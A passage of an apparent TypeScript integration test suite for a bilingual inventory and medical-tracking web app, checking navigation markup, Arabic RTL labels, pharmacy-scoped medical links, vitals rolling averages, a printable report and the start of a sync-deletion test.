      Boolean(soSignBtn) &&
      soSignLabel.textContent === 'Sign In / Register';

    // Markup assertions on both index.html and public/index.html
    const rootHtml = fs.readFileSync(path.resolve(process.cwd(), 'index.html'), 'utf-8');
    const pubHtml = fs.readFileSync(path.resolve(process.cwd(), 'public/index.html'), 'utf-8');
    const checkNavMarkup = (html: string) => {
      const headerStart = html.indexOf('<header');
      const headerEnd = html.indexOf('</header>', headerStart);
      const headerSlice = headerStart !== -1 && headerEnd !== -1 ? html.slice(headerStart, headerEnd) : '';
      const navStart = html.indexOf('<nav id="mobile-bottom-nav"');
      const navEnd = html.indexOf('</nav>', navStart);
      const navSlice = navStart !== -1 && navEnd !== -1 ? html.slice(navStart, navEnd) : '';
      const primaryNavStart = html.indexOf('<nav id="app-primary-nav"');
      const primaryNavEnd = html.indexOf('</nav>', primaryNavStart);
      const primaryNavSlice = primaryNavStart !== -1 && primaryNavEnd !== -1 ? html.slice(primaryNavStart, primaryNavEnd) : '';
      const primaryNavOpenTag = primaryNavSlice.slice(0, primaryNavSlice.indexOf('>') + 1);
      const footerEnd = html.indexOf('</footer>');
      const navOpenTag = navSlice.slice(0, navSlice.indexOf('>') + 1);
      const brandWrapIdx = headerSlice.indexOf('id="header-brand-wrap"');
      const actionsWrapIdx = headerSlice.indexOf('id="header-actions-wrap"');
      const privacyNotifGroupIdx = headerSlice.indexOf('id="header-privacy-notif-group"');
      const titleIdx = headerSlice.indexOf('id="header-app-title"');
      const privacyIdx = headerSlice.indexOf('id="header-privacy-toggle-btn"');
      const notifIdx = headerSlice.indexOf('id="notification-center"');
      return (
        brandWrapIdx !== -1 &&
        actionsWrapIdx !== -1 &&
        privacyNotifGroupIdx !== -1 &&
        titleIdx !== -1 &&
        privacyIdx !== -1 &&
        notifIdx !== -1 &&
        brandWrapIdx < titleIdx &&
        titleIdx < actionsWrapIdx &&
        actionsWrapIdx < privacyNotifGroupIdx &&
        privacyNotifGroupIdx < privacyIdx &&
        privacyIdx < notifIdx &&
        !headerSlice.includes('id="header-profile-menu-wrap"') &&
        !headerSlice.includes('id="header-profile-btn"') &&
        !headerSlice.includes('id="profile-dropdown-menu"') &&
        headerSlice.includes('sm:end-0') &&
        !headerSlice.includes('sm:right-0') &&
        primaryNavOpenTag.includes('hidden md:flex') &&
        !primaryNavOpenTag.includes(' flex ') &&
        primaryNavSlice.includes('id="nav-tab-stock"') &&
        primaryNavSlice.includes('id="desktop-nav-stock-label">Stock</span>') &&
        !primaryNavSlice.includes('Inventory &amp; Supply Hub') &&
        footerEnd !== -1 &&
        navStart > footerEnd &&
        navOpenTag.includes('md:hidden') &&
        !navOpenTag.includes('class="hidden') &&
        navSlice.includes('id="mobile-nav-stock-label"') &&
        navSlice.includes('>Stock</span>') &&
        navSlice.includes('id="mobile-nav-profile-btn"') &&
        navSlice.includes('id="mobile-nav-profile-avatar"') &&
        navSlice.includes('<svg') &&
        navSlice.includes('id="mobile-nav-profile-label"') &&
        !navSlice.includes('id="mobile-nav-settings-btn"') &&
        headerSlice.includes('id="header-theme-toggle-btn"') &&
        headerSlice.includes('id="header-lang-toggle-btn"') &&
        headerSlice.indexOf('id="header-theme-toggle-btn"') < privacyNotifGroupIdx &&
        headerSlice.indexOf('id="header-lang-toggle-btn"') < privacyNotifGroupIdx &&
        html.includes('id="profile-dropdown-menu"') &&
        html.includes('id="profile-menu-backdrop"') &&
        html.includes('id="dropdown-user-name"') &&
        html.includes('id="dropdown-user-email"') &&
        html.includes('id="dropdown-user-role"') &&
        html.includes('id="dropdown-user-tier"') &&
        html.includes('window.ForecasterSubscription?.openModal()') &&
        !html.includes('id="profile-menu-subscription-btn"') &&
        !html.includes('id="profile-menu-theme-btn"') &&
        !html.includes('id="profile-menu-lang-btn"') &&
        html.includes('id="mobile-beta-feedback-btn"') &&
        html.includes('id="header-beta-feedback-btn"') &&
        html.includes('id="profile-menu-settings-btn"') &&
        html.includes('id="profile-menu-feedback-btn"') &&
        html.includes('id="profile-menu-signout-btn"')
      );
    };
    const markupValid = checkNavMarkup(rootHtml) && checkNavMarkup(pubHtml);

    // Bilingual header + mobile/desktop stock & profile label & menu RTL i18n check
    const wkCtrlUiCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/workspace-controls.js'), 'utf-8');
    const hdrI18nDom = createMockDomEnv({ forecaster_lang: 'ar', forecaster_privacy_masked: 'true' });
    (hdrI18nDom.sandbox.document as any).documentElement = { lang: 'en', dir: 'ltr' };
    const hdrTitleEl = hdrI18nDom.getOrCreateEl('header-app-title', 'h1');
    const hdrPrivacyBtnEl = hdrI18nDom.getOrCreateEl('header-privacy-toggle-btn', 'button');
    const hdrPrivacyIconEl = hdrI18nDom.getOrCreateEl('header-privacy-icon', 'span');
    const hdrPrivacyLabelEl = hdrI18nDom.getOrCreateEl('header-privacy-label', 'span');
    const hdrBellBtnEl = hdrI18nDom.getOrCreateEl('notification-bell-btn', 'button');
    const mobileStockLabelEl = hdrI18nDom.getOrCreateEl('mobile-nav-stock-label', 'span');
    const desktopStockLabelEl = hdrI18nDom.getOrCreateEl('desktop-nav-stock-label', 'span');
    const mobileProfileLabelEl = hdrI18nDom.getOrCreateEl('mobile-nav-profile-label', 'span');
    const profileSettingsTitleEl = hdrI18nDom.getOrCreateEl('profile-menu-settings-title', 'span');
    const profileAdminTitleEl = hdrI18nDom.getOrCreateEl('profile-menu-admin-title', 'span');
    vm.runInNewContext(wkCtrlUiCode, hdrI18nDom.sandbox);
    hdrI18nDom.sandbox.window.ForecasterI18n.applyDocumentDirection('ar');
    hdrI18nDom.sandbox.window.ForecasterPrivacy.syncHeaderButton();
    const headerI18nValid =
      hdrI18nDom.sandbox.document.documentElement.dir === 'rtl' &&
      hdrTitleEl.textContent === 'فوركاستر برو' &&
      hdrPrivacyIconEl.textContent === '🙈' &&
      hdrPrivacyLabelEl.textContent === 'الخصوصية مفعلة' &&
      hdrPrivacyLabelEl.className.includes('sm:inline') &&
      hdrBellBtnEl.getAttribute('aria-label') === 'فتح الإشعارات' &&
      hdrPrivacyBtnEl.getAttribute('aria-pressed') === 'true' &&
      mobileStockLabelEl.textContent === 'المخزون' &&
      desktopStockLabelEl.textContent === 'المخزون' &&
      mobileProfileLabelEl.textContent === 'الحساب' &&
      profileSettingsTitleEl.textContent === 'الإعدادات' &&
      profileAdminTitleEl.textContent === 'لوحة الإدارة';

    assert(
      loggedOutHidden &&
      spoofedDenied &&
      demoDenied &&
      adminAllowed &&
      orgMemberAllowed &&
      explicitBetaAllowed &&
      mobileSheetOpened &&
      mobileSheetClosed &&
      signedOutNavVisible &&
      markupValid &&
      headerI18nValid,
      'BetaUiNav 18.6: Beta Feedback gating works, header places App Name opposite Privacy + Notifications, nav splits mobile bottom vs desktop top, Stock tab matches, and mobile bottom nav opens Profile sheet cleanly',
      `loggedOut=${loggedOutHidden} spoofDenied=${spoofedDenied} demoDenied=${demoDenied} admin=${adminAllowed} org=${orgMemberAllowed} beta=${explicitBetaAllowed} open=${mobileSheetOpened} close=${mobileSheetClosed} signedOutNav=${signedOutNavVisible} markup=${markupValid} hdrI18n=${headerI18nValid}`
    );

    // 18.7: Desktop nav profile button + Settings Sign-Out fallback + Tailwind CDN load order + PWA SW update flags
    const desktopDom = createMockDomEnv();
    desktopDom.sandbox.window.innerWidth = 1280;
    const dskBtn = desktopDom.getOrCreateEl('desktop-nav-profile-btn', 'button');
    const dskMenu = desktopDom.getOrCreateEl('profile-dropdown-menu', 'div');
    dskMenu.className = 'hidden';
    (dskMenu as any).removeAttribute = function(k: string) { delete this.attributes[k]; };
    (dskMenu as any).querySelectorAll = () => [];
    const dskBackdrop = desktopDom.getOrCreateEl('profile-menu-backdrop', 'div');
    dskBackdrop.className = 'hidden';
    (dskBackdrop as any).removeAttribute = function(k: string) { delete this.attributes[k]; };
    const dskFallbackBtn = desktopDom.getOrCreateEl('settings-signout-fallback-btn', 'button');
    const dskFallbackLabel = desktopDom.getOrCreateEl('settings-signout-fallback-label', 'span');
    desktopDom.storage.set('forecaster_auth_token', 'tok_dsk_1');
    desktopDom.storage.set('forecaster_auth_user', JSON.stringify({ id: 'usr_dsk_1', name: 'Desk Owner', email: 'desk@testcorp.local', workspaceRole: 'owner' }));
    vm.runInNewContext(authManagerUiCode, desktopDom.sandbox);
    desktopDom.sandbox.window.ForecasterAuth.updateUI();
    desktopDom.sandbox.window.ForecasterAuth.toggleProfileDropdown({ preventDefault() {}, stopPropagation() {} }, 'desktop');
    const desktopOpened =
      dskMenu.getAttribute('data-anchor') === 'desktop-nav' &&
      dskMenu.getAttribute('data-open') === 'true' &&
      dskMenu.style.display === 'block' &&
      dskBtn.getAttribute('aria-expanded') === 'true' &&
      dskFallbackBtn &&
      dskFallbackLabel.textContent === 'Sign Out';
    desktopDom.sandbox.window.ForecasterAuth.closeProfileDropdown();
    const viteCfgText = fs.readFileSync(path.resolve(process.cwd(), 'vite.config.ts'), 'utf-8');
    const checkCssOrderAndMarkup = (html: string) => {
      const twIdx = html.indexOf('https://cdn.tailwindcss.com');
      const cssIdx = html.indexOf('href="/styles/forecaster.css"');
      return (
        twIdx !== -1 &&
        cssIdx > twIdx &&
        html.includes('id="desktop-nav-profile-btn"') &&
        html.includes('id="desktop-nav-profile-avatar"') &&
        html.includes('id="desktop-nav-profile-label"') &&
        html.includes('id="settings-signout-fallback-btn"') &&
        html.includes('id="settings-auth-session-status"')
      );
    };
    const pwaSwFlagsOk =
      viteCfgText.includes('cleanupOutdatedCaches: true') &&
      viteCfgText.includes('skipWaiting: true') &&
      viteCfgText.includes('clientsClaim: true');
    assert(
      desktopOpened && checkCssOrderAndMarkup(rootHtml) && checkCssOrderAndMarkup(pubHtml) && pwaSwFlagsOk,
      'ProfileFallback 18.7: Desktop Profile dropdown & Settings Sign-Out fallback active, forecaster.css loads after Tailwind CDN, and PWA Workbox skips waiting',
      `desktopOpened=${desktopOpened} rootOk=${checkCssOrderAndMarkup(rootHtml)} pubOk=${checkCssOrderAndMarkup(pubHtml)} pwa=${pwaSwFlagsOk}`
    );

    // 18.8: Medical Cases links belong strictly to Pharmacy (absent from Stock & Spare Parts)
    const countClassInSlice = (slice: string, cls: string) =>
      (slice.match(new RegExp(`class="[^"]*\\b${cls}\\b[^"]*"`, 'g')) || []).length;
    const extractPanelSlice = (html: string, startId: string, endMarkers: string[]) => {
      const startMarker = `id="${startId}"`;
      const startIdx = html.indexOf(startMarker);
      if (startIdx === -1) return '';
      let endIdx = html.length;
      for (const m of endMarkers) {
        const idx = html.indexOf(m, startIdx + startMarker.length);
        if (idx !== -1 && idx < endIdx) endIdx = idx;
      }
      return html.slice(startIdx, endIdx);
    };
    const assertMedicalUiLinksScopedToPharmacy = (htmlByRoot: Record<string, string>) => {
      const roots = Object.entries(htmlByRoot);
      assert(roots.length > 0, 'MedicalUi 18.8: expected at least one HTML root (src/public)');
      for (const [rootLabel, html] of roots) {
        const stockSlice = extractPanelSlice(html, 'stock-module-panel', ['id="pharmacy-module-panel"']);
        const pharmacySlice = extractPanelSlice(html, 'pharmacy-module-panel', ['id="spareparts-module-panel"', 'id="view-medical"']);
        const pharmacyStockSlice = extractPanelSlice(html, 'pharmacy-stock-subpanel', ['id="pharmacy-history-subpanel"', 'id="spareparts-module-panel"']);
        const sparePartsSlice = extractPanelSlice(html, 'spareparts-module-panel', ['id="view-medical"', 'id="view-rentals"']);

        assert(pharmacySlice.length > 0, `${rootLabel}: missing #pharmacy-module-panel`);
        assert(html.includes('id="pharm-subtab-btn-medical"'), `${rootLabel}: missing #pharm-subtab-btn-medical`);
        assert(html.includes('id="pharmacy-medical-subpanel"'), `${rootLabel}: missing #pharmacy-medical-subpanel`);
        assert(!html.includes('id="stock-medical-cases-btn"'), `${rootLabel}: legacy #stock-medical-cases-btn must be removed`);
        assert(countClassInSlice(stockSlice, 'btn-switch-medical') === 0, `${rootLabel}: #stock-module-panel must not contain .btn-switch-medical`);
        assert(countClassInSlice(sparePartsSlice, 'btn-switch-medical') === 0, `${rootLabel}: #spareparts-module-panel must not contain .btn-switch-medical`);

        const pharmacySwitchCount = countClassInSlice(pharmacySlice, 'btn-switch-medical');
        const pharmacyStockSwitchCount = countClassInSlice(pharmacyStockSlice, 'btn-switch-medical');
        const totalSwitchCount = countClassInSlice(html, 'btn-switch-medical');
        assert(pharmacySwitchCount >= 1, `${rootLabel}: #pharmacy-module-panel must retain at least one .btn-switch-medical link`);
        assert(pharmacyStockSwitchCount >= 1, `${rootLabel}: #pharmacy-stock-subpanel must retain the Medical Cases .btn-switch-medical link`);
        assert(
          totalSwitchCount === pharmacySwitchCount,
          `${rootLabel}: found ${totalSwitchCount - pharmacySwitchCount} .btn-switch-medical element(s) outside #pharmacy-module-panel`
        );
      }
    };
    assertMedicalUiLinksScopedToPharmacy({ 'index.html': rootHtml, 'public/index.html': pubHtml });

    const appCoreCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/app-core.js'), 'utf-8');
    const medUiDom = createMockDomEnv();
    const viewStockEl = medUiDom.getOrCreateEl('view-stock', 'section');
    const viewMedEl = medUiDom.getOrCreateEl('view-medical', 'div');
    const stockPanelEl = medUiDom.getOrCreateEl('stock-module-panel', 'div');
    const pharmPanelEl = medUiDom.getOrCreateEl('pharmacy-module-panel', 'div');
    const sparePanelEl = medUiDom.getOrCreateEl('spareparts-module-panel', 'div');
    const pharmStockSub = medUiDom.getOrCreateEl('pharmacy-stock-subpanel', 'div');
    const pharmMedSub = medUiDom.getOrCreateEl('pharmacy-medical-subpanel', 'div');
    const pharmHistSub = medUiDom.getOrCreateEl('pharmacy-history-subpanel', 'div');
    const btnMedSwitch = medUiDom.getOrCreateEl('btn-switch-med-mock', 'button');
    (medUiDom.sandbox.document as any).querySelectorAll = (sel: string) => (sel === '.btn-switch-medical' ? [btnMedSwitch] : []);
    let switchedToMedical = false;
    medUiDom.sandbox.window.renderPharmacyStock = () => {};
    medUiDom.sandbox.window.renderMedicalCasesList = () => {};
    medUiDom.sandbox.window.updateMedicalI18nLabels = () => {};
    vm.runInNewContext(appCoreCode, medUiDom.sandbox);
    const realSwitchView = medUiDom.sandbox.window.switchView;
    medUiDom.sandbox.window.switchView = (v: string, el?: any) => {
      if (v === 'medical') switchedToMedical = true;
      return realSwitchView(v, el);
    };
    // Verify setStockPharmacyModule('pharmacy') activates Pharmacy and hides Stock/Spare Parts
    medUiDom.sandbox.window.setStockPharmacyModule('pharmacy', { subTab: 'stock' });
    const pharmOpened =
      !pharmPanelEl.classList.contains('hidden') &&
      pharmPanelEl.style.display === '' &&
      stockPanelEl.classList.contains('hidden') &&
      sparePanelEl.classList.contains('hidden') &&
      !pharmStockSub.classList.contains('hidden') &&
      pharmHistSub.classList.contains('hidden');
    // Verify setStockPharmacyModule('medical') delegates cleanly to switchView('medical')
    medUiDom.sandbox.window.setStockPharmacyModule('medical', { skipSync: true });
    const medDelegated =
      switchedToMedical &&
      !viewMedEl.classList.contains('hidden') &&
      !pharmMedSub.classList.contains('hidden') &&
      pharmMedSub.style.display === 'block';
    const enMedI18n = medUiDom.sandbox.window.getMedicalI18n();
    medUiDom.storage.set('forecaster_lang', 'ar');
    const arMedI18n = medUiDom.sandbox.window.getMedicalI18n();
    // Verify backward-compatible vitals soft validation
    const legacyVitalsNorm = medUiDom.sandbox.window.normalizeVisitVitals(undefined);
    const softWarnRes = medUiDom.sandbox.window.validateVisitVitals({
      bp: { systolic: 90, diastolic: null, pulse: 250, context: 'clinic', recordedAt: '2027-01-02T10:00' },
      glucose: { value: 0, unit: 'mg/dL', context: 'fasting', recordedAt: '2027-01-02T10:00' }
    });
    const vitalsOk =
      legacyVitalsNorm === null &&
      softWarnRes.warnings.includes('bp_incomplete_pair') &&
      softWarnRes.warnings.includes('pulse_out_of_range') &&
      softWarnRes.warnings.includes('glucose_non_positive');
    assert(
      pharmOpened && medDelegated && vitalsOk && enMedI18n.tabMedicalCases === 'Medical Cases' && arMedI18n.tabMedicalCases === 'الحالات الطبية' && arMedI18n.tabMedical === 'الملف الطبي',
      'MedicalUi 18.8: Medical Cases links scoped strictly to Pharmacy, delegation works, vitals soft-validation passes, and EN/AR i18n holds',
      `pharmOpened=${pharmOpened} medDelegated=${medDelegated} vitalsOk=${vitalsOk} enMed=${enMedI18n.tabMedicalCases} arMed=${arMedI18n.tabMedicalCases}`
    );

    // 18.8b: Medical Cases Visit Types, Home Follow-Up mode, Explicit Pulse, Rolling Averages & Printable Bilingual Report
    const medWin = medUiDom.sandbox.window;
    medWin.transactions = [];
    medWin.medicalCases = [];
    medWin.medicalDeductionLogs = [];
    medWin.persistMedicalCases = () => {};
    medWin.saveTransactions = () => {};
    medWin.renderTransactions = () => {};
    medWin.renderMedicalFileViews = () => {};
    medWin.updateDashboard = () => {};
    medWin.triggerToast = () => {};
    medUiDom.storage.set('forecaster_lang', 'en');

    // (a) Backward compatibility: omitted visitType defaults to "doctor_visit"
    const legacyNormVisit = medWin.normalizeMedicalVisitRecord({
      id: 'v_legacy_1',
      visitDate: '2027-01-01',
      doctor: 'Dr. Legacy',
      totalBill: 200,
      patientPaid: 50,
      vitals: { bp: { systolic: 122, diastolic: 80, pulse: 74, context: 'clinic', recordedAt: '2027-01-01T09:00' } }
    });
    const visitTypeBackwardCompatOk =
      legacyNormVisit.visitType === 'doctor_visit' &&
      medWin.getEffectiveVisitPulse(legacyNormVisit) === 74 &&
      medWin.getEffectiveVisitPulse({ pulse: 68, vitals: { bp: { systolic: 120, diastolic: 80, pulse: 90 } } }) === 68;

    // (b) Home Follow-Up saves BP, explicit pulse, and glucose without creating transactions or incrementing clinical counts
    const saveHomeRes = medWin.saveMedicalCaseData({
      title: 'Hypertension Follow-Up',
      patientName: 'Tariq',
      status: 'active',
      createdAt: '2026-12-01',
      visits: [
        {
          visitId: 'v_er_1',
          visitType: 'emergency_room',
          visitDate: '2026-12-20',
          doctorName: 'Dr. ER',
          specialty: 'Emergency',
          facilityType: 'er',
          billing: { grossAmount: 500, insuranceCovered: true, coverageMode: 'amount', coverageValue: 400 },
          vitals: { bp: { systolic: 150, diastolic: 95, pulse: 98, context: 'clinic', recordedAt: '2026-12-20T14:00:00Z' } }
        },
        {
          visitId: 'v_hf_1',
          visitType: 'home_followup',
          visitDate: '2027-01-01',
          visitTime: '08:30',
          doctorName: 'ShouldBeCleared',
          specialty: 'Cardiology',
          facilityType: 'clinic',
          billing: { grossAmount: 999, insuranceCovered: true, coverageMode: 'amount', coverageValue: 100 },
          pulse: 32, // Extreme low pulse -> soft warning, MUST NOT block save
          notes: 'Took Lisinopril 10mg at 08:00',
          vitals: {
            bp: { systolic: 124, diastolic: 82, context: 'home', recordedAt: '2027-01-01T08:30:00Z' },
            glucose: { value: 6.0, unit: 'mmol/L', context: 'fasting', recordedAt: '2027-01-01T08:30:00Z' }
          }
        }
      ]
    });
    const savedHfCase = saveHomeRes?.medicalCase;
    const hfVisit = savedHfCase?.visits?.find((v: any) => v.visitId === 'v_hf_1');
    const hfCounts = medWin.computeCaseVisitCounts(savedHfCase?.visits || []);
    const hfTotals = medWin.computeCaseFinancialTotals(savedHfCase?.visits || []);
    const hfTxns = (medWin.transactions || []).filter((tx: any) => tx.medicalCaseId === savedHfCase?.id);
    const extremeHighWarn = medWin.validateVisitVitals({ bp: null, glucose: null }, 195);
    const extremeLowWarn = medWin.validateVisitVitals({ bp: null, glucose: null }, 32);
    const hfOk =
      Boolean(saveHomeRes?.ok) &&
      Boolean(hfVisit) &&
      hfVisit.visitType === 'home_followup' &&
      hfVisit.pulse === 32 &&
      hfVisit.billing.grossAmount === 0 &&
      hfVisit.billing.netOutOfPocket === 0 &&
      hfVisit.doctorName === '' &&
      hfVisit.specialty === '' &&
      hfCounts.emergency_room === 1 &&
      hfCounts.home_followup === 1 &&
      hfCounts.clinicalTotal === 1 &&
      hfTotals.totalVisitsCount === 1 &&
      hfTotals.totalHomeFollowupsCount === 1 &&
      hfTotals.totalGross === 500 &&
      hfTotals.totalOutOfPocket === 100 &&
      hfTxns.length === 1 &&
      hfTxns.every((tx: any) => tx.medicalVisitId !== 'v_hf_1') &&
      extremeHighWarn.warnings.includes('pulse_out_of_range') &&
      extremeLowWarn.warnings.includes('pulse_out_of_range');

    // (c) Rolling averages: exact 7d/30d cutoffs, mixed glucose unit normalization, independent n counts, empty windows, invalid dates, read-only, scoping
    const anchor = new Date('2027-01-15T12:00:00.000Z');
    const DAY = 24 * 60 * 60 * 1000;
    const at = (offsetMs: number) => new Date(anchor.getTime() + offsetMs).toISOString();
    const rollingInput = [
      {
        caseId: 'case_roll',
        patientName: 'Tariq',
        visitDate: '2027-01-08',
        pulse: 70,
        vitals: {
          bp: { systolic: 120, diastolic: 80, recordedAt: at(-7 * DAY) },
          glucose: { value: 100, unit: 'mg/dL', recordedAt: at(-7 * DAY) }
        }
      },
      {
        caseId: 'case_roll',
        patientName: 'Tariq',
        visitDate: '2027-01-15',
        vitals: {
          bp: { systolic: 130, diastolic: 84, pulse: 80, recordedAt: at(0) },
          glucose: { value: 10.0, unit: 'mmol/L', recordedAt: at(0) }
        }
      },
      {
        caseId: 'case_roll',
        patientName: 'Tariq',
        visitDate: '2027-01-08',
        pulse: 60,
        pulseRecordedAt: at(-7 * DAY - 1)
      },
      {
        caseId: 'case_roll',
        patientName: 'Tariq',
        visitDate: '2026-12-16',
        vitals: {
          glucose: { value: 140, unit: 'mg/dL', recordedAt: at(-30 * DAY) }
        }
      },
      {
        caseId: 'case_roll',
        patientName: 'Tariq',
        visitDate: '2026-12-16',
        pulse: 110,
        pulseRecordedAt: at(-30 * DAY - 1)
      },
      {
        caseId: 'case_roll',
        patientName: 'Tariq',
        visitDate: '2027-01-15',
        pulse: 150,
        pulseRecordedAt: at(1)
      },
      {
        caseId: 'case_roll',
        patientName: 'Tariq',
        visitDate: '2027-02-30',
        pulse: 72
      },
      {
        caseId: 'case_other',
        patientName: 'Other Patient',
        visitDate: '2027-01-15',
        pulse: 199,
        vitals: {
          bp: { systolic: 200, diastolic: 120, recordedAt: at(0) },
          glucose: { value: 400, unit: 'mg/dL', recordedAt: at(0) }
        }
      }
    ];
    const snapshotBefore = JSON.stringify(rollingInput);
    const rollMg = medWin.computeMedicalVitalsRollingAverages(rollingInput, anchor, {
      displayUnit: 'mg/dL',
      caseId: 'case_roll',
      patientName: 'Tariq'
    });
    const rollMmol = medWin.computeMedicalVitalsRollingAverages(rollingInput, anchor, {
      displayUnit: 'mmol/L',
      caseId: 'case_roll',
      patientName: 'Tariq'
    });
    const rollEmpty = medWin.computeMedicalVitalsRollingAverages([], anchor, { displayUnit: 'mg/dL' });
    const snapshotAfter = JSON.stringify(rollingInput);
    const rollingOk =
      snapshotBefore === snapshotAfter &&
      rollMg.windows.d7.nBp === 2 &&
      rollMg.windows.d7.bp.systolic === 125 &&
      rollMg.windows.d7.bp.diastolic === 82 &&
      rollMg.windows.d7.nPulse === 2 &&
      rollMg.windows.d7.pulse.value === 75 &&
      rollMg.windows.d7.nGlucose === 2 &&
      rollMg.windows.d7.glucose.value === 140 &&
      rollMg.windows.d7.mixedGlucoseUnits === true &&
      rollMg.windows.d30.nBp === 2 &&
      rollMg.windows.d30.nPulse === 3 &&
      rollMg.windows.d30.pulse.value === 70 &&
      rollMg.windows.d30.nGlucose === 3 &&
      rollMmol.windows.d7.glucose.value === 7.8 &&
      rollMmol.windows.d7.glucose.unit === 'mmol/L' &&
      rollMg.excludedInvalidDates >= 1 &&
      rollEmpty.windows.d7.bp === null &&
      rollEmpty.windows.d7.pulse === null &&
      rollEmpty.windows.d7.glucose === null &&
      rollEmpty.windows.d30.bp === null &&
      rollEmpty.windows.d30.pulse === null &&
      rollEmpty.windows.d30.glucose === null &&
      !JSON.stringify(rollEmpty).includes('NaN');

    // (d) Printable bilingual report HTML covers all 5 visit types, rolling averages, Pulse (bpm), chronological rows, attachments & deduction logs
    medWin.medicalDeductionLogs = [
      {
        id: 'ded_log_rep_1',
        medicalCaseId: 'case_rep_1',
        deductedAt: '2027-01-10T09:00:00Z',
        itemNameSnapshot: 'Metformin 500mg',
        stockDeducted: 2,
        unit: 'strips',
        status: 'deducted',
        note: 'Dispensed from home cabinet'
      },
      {
        id: 'ded_log_rep_2',
        caseId: 'case_rep_1',
        deductedAt: '2027-01-12T09:00:00Z',
        itemNameSnapshot: 'Amlodipine 5mg',
        stockDeducted: 1,
        unit: 'box',
        status: 'deducted'
      }
    ];
    const reportCase = {
      id: 'case_rep_1',
      title: 'Comprehensive Cardio-Metabolic Case',
      patientName: 'Tariq Al-Mansoor',
      status: 'active',
      createdAt: '2026-12-01',
      visits: [
        {
          visitId: 'rv_1',
          visitType: 'emergency_room',
          visitDate: '2026-12-18',
          visitTime: '11:00',
          doctorName: 'Dr. A',
          specialty: 'ER',
          facilityType: 'er',
          notes: 'Acute spike',
          labTests: [{ labId: 'lb_1', name: 'Troponin', attachmentIds: ['doc_ecg_1'] }],
          attachments: [{ docId: 'doc_ecg_1', fileName: 'ecg-report.pdf', mimeType: 'application/pdf' }],
          vitals: { bp: { systolic: 160, diastolic: 100, pulse: 104, recordedAt: '2026-12-18T11:00:00Z' } }
        },
        { visitId: 'rv_2', visitType: 'doctor_visit', visitDate: '2026-12-28', visitTime: '09:00', doctorName: 'Dr. B', specialty: 'Internal', facilityType: 'clinic', notes: 'Started beta blocker', pulse: 82, vitals: { bp: { systolic: 140, diastolic: 88, recordedAt: '2026-12-28T09:00:00Z' } } },
        { visitId: 'rv_3', visitType: 'clinic', visitDate: '2027-01-05', visitTime: '10:00', doctorName: 'Dr. C', specialty: 'Family', facilityType: 'clinic', notes: 'Routine check', vitals: { glucose: { value: 118, unit: 'mg/dL', context: 'fasting', recordedAt: '2027-01-05T10:00:00Z' } } },
        {
          visitId: 'rv_4',
          visitType: 'outpatient_clinic',
          visitDate: '2027-01-10',
          visitTime: '12:00',
          doctorName: 'Dr. D',
          specialty: 'Cardiology',
          facilityType: 'hospital',
          notes: 'Echo follow-up',
          imagingTests: [{ imagingId: 'im_1', name: 'Echocardiogram', attachmentIds: ['doc_echo_1'] }],
          attachments: [{ docId: 'doc_echo_1', fileName: 'echo-scan.png', mimeType: 'image/png' }],
          pulse: 74,
          vitals: { bp: { systolic: 128, diastolic: 82, recordedAt: '2027-01-10T12:00:00Z' } }
        },
        { visitId: 'rv_5', visitType: 'home_followup', visitDate: '2027-01-14', visitTime: '08:00', notes: 'Morning home reading post-dose', pulse: 68, vitals: { bp: { systolic: 122, diastolic: 78, recordedAt: '2027-01-14T08:00:00Z' }, glucose: { value: 5.8, unit: 'mmol/L', context: 'fasting', recordedAt: '2027-01-14T08:00:00Z' } } }
      ]
    };
    const enRepHtml = medWin.buildMedicalReportHtml(reportCase, 'en', { generatedAt: anchor, displayUnit: 'mg/dL' });
    const arRepHtml = medWin.buildMedicalReportHtml(reportCase, 'ar', { generatedAt: anchor, displayUnit: 'mmol/L' });
    const emptyRepHtml = medWin.buildMedicalReportHtml({ id: 'case_empty', title: 'Empty Case', patientName: 'None', status: 'active', visits: [] }, 'en', { generatedAt: anchor });
    const reportAll5Counts =
      enRepHtml.includes('data-count-visit-type="emergency_room"') &&
      enRepHtml.includes('data-count-visit-type="doctor_visit"') &&
      enRepHtml.includes('data-count-visit-type="clinic"') &&
      enRepHtml.includes('data-count-visit-type="outpatient_clinic"') &&
      enRepHtml.includes('data-count-visit-type="home_followup"');
    const reportChronoOk =
      enRepHtml.indexOf('2026-12-18') < enRepHtml.indexOf('2027-01-14') &&
      enRepHtml.includes('Pulse (bpm)') &&
      enRepHtml.includes('7-Day Avg') &&
      enRepHtml.includes('30-Day Avg') &&
      enRepHtml.includes('ecg-report.pdf') &&
      enRepHtml.includes('echo-scan.png') &&
      enRepHtml.includes('Metformin 500mg') &&
      enRepHtml.includes('Amlodipine 5mg') &&
      enRepHtml.includes('tabular-nums') &&
      enRepHtml.includes('2027-01-15') &&
      arRepHtml.includes('dir="rtl"') &&
      arRepHtml.includes('متابعة منزلية') &&
      emptyRepHtml.includes('No readings') &&
      !emptyRepHtml.includes('NaN');
    const htmlHomeBtnParity =
      rootHtml.includes('id="btn-medcase-add-home-followup"') &&
      pubHtml.includes('id="btn-medcase-add-home-followup"');

    assert(
      visitTypeBackwardCompatOk && hfOk && rollingOk && reportAll5Counts && reportChronoOk && htmlHomeBtnParity,
      'MedicalUi 18.8b: Visit types, Home Follow-Up zero-billing, explicit Pulse, rolling averages & bilingual printable report pass',
      `visitType=${visitTypeBackwardCompatOk} hfOk=${hfOk} rollingOk=${rollingOk} reportAll5=${reportAll5Counts} reportChrono=${reportChronoOk} htmlBtn=${htmlHomeBtnParity}`
    );

    // 18.9: Deleted transfers + paired fees do not resurrect across client sync pulls, server member syncs, or Demo Mode
    const syncRegEmail = `sync_reg_${Date.now()}@testcorp.local`;
    const syncRegPw = 'SynthTransferTest#9921';
    const regSyncOwner = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'Sync Owner', email: syncRegEmail, password: syncRegPw })
    });
    const syncOwnerToken = regSyncOwner.body?.token;
    const syncVaultId = regSyncOwner.body?.user?.vaultId;
    const syncMemberEmail = `sync_mem_${Date.now()}@testcorp.local`;
    const mkMemRes = await request('/api/auth/sub-users', {
      method: 'POST',
      headers: { Authorization: `Bearer ${syncOwnerToken}` },
      body: JSON.stringify({ name: 'Sync Member', email: syncMemberEmail, role: 'member' })
    });
    const memLoginRes = await request('/api/auth/login', {
      method: 'POST',
      body: JSON.stringify({ email: syncMemberEmail, password: mkMemRes.body?.temporaryPassword })
    });
    const syncMemToken = memLoginRes.body?.token;

    const trId = 'tr_delete_test_1';
    const feeId = 'txn_fee_delete_test_1';
